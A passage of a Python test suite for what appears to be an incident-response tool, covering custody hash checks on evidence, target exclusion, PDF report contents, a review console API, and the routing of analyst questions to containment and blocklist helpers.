        assert "DRAFT" in run("report", folder, "--known-good", folder / "g.txt").output

    def test_what_is_excluded_is_not_on_the_list_of_targets(self, folder):
        run("use", folder, "--packages", CASE)
        assert run("targets", folder).exit_code == 1, "nobody said yet what must never be touched"
        eng.answer(folder, {"exclude": "none"})
        assert run("targets", folder).exit_code == 0 and (folder / "next" / "targets.txt").read_text() == "fs-03\n"
        eng.answer(folder, {"exclude": "fs-*"})
        assert "left out" in run("targets", folder).output and (folder / "next" / "targets.txt").read_text() == ""

    def test_another_case_number_is_said_in_the_report(self, tmp_path):
        eng.start(tmp_path / "e", "CASE-2")
        run("use", tmp_path / "e", "--packages", CASE)
        run("report", tmp_path / "e")
        t = pdf_text((tmp_path / "e" / "report.pdf").read_bytes()).replace("\n", " ")
        assert "Incident report, case CASE-2" in t and "under the number IR-2026-045" in t

    def test_a_tampered_collection_is_not_used(self, folder, tmp_path):
        shutil.copytree(CASE, tmp_path / "c")
        (tmp_path / "c" / "db-02" / "events.json").write_text("[]")
        r = run("use", folder, "--packages", tmp_path / "c")
        assert "rejected for custody failure" in r.output
        assert run("report", folder).exit_code == 0 and "failed the check of their hashes" in pdf_text((folder / "report.pdf").read_bytes()).replace("\n", " ")

    def test_the_console_and_the_questions(self, sample, folder):
        from afa.gui import create_app
        items = casebook.find_all(open_case(CASE))
        c = TestClient(create_app({"packages": CASE, "engagement": folder}))
        assert c.get("/api/findings").json()["register"]["to_review"] == len(items)
        casebook.review(folder, items, items[0]["id"], "confirmed", "T", "x")
        s = c.get("/api/findings").json()
        assert s["register"]["to_review"] == len(items) - 1 and s["advice"]["steps"] and "c_findings" in c.get("/").text
        assert TestClient(create_app({"package": f"{CASE}/db-02"})).get("/api/findings").status_code == 404
        assert case_dispatch("case_containment", {}, sample)["steps"] and case_dispatch("case_blocklist", {}, sample)["block"]
        for q, tool in (("How do we contain this?", "case_containment"), ("What should we do now?", "case_containment"), ("How do we evict them?", "case_containment"), ("What can the SOC block?", "case_blocklist"), ("Which IPs should be blocked?", "case_blocklist"), ("How do I contain the ransomware?", "case_containment"), ("What should we block?", "case_blocklist"), ("Give me the block list", "case_blocklist")):
            a = CaseOfflinePlanner().investigate(q, sample)
            assert a.grounded and [t.name for t in a.tool_calls] == [tool], q
        for q in ("Was it blocked by Defender?", "Which files contained the note?", "What does the archive contain?", "Which PowerShell script block ran on WEB-01?", "Which logons were blocked at DC-01?", "What should we do about the clock on WEB-01?", "Did they evict anyone?"):
            assert not {t.name for t in CaseOfflinePlanner().investigate(q, sample).tool_calls} & {"case_containment", "case_blocklist"}, q
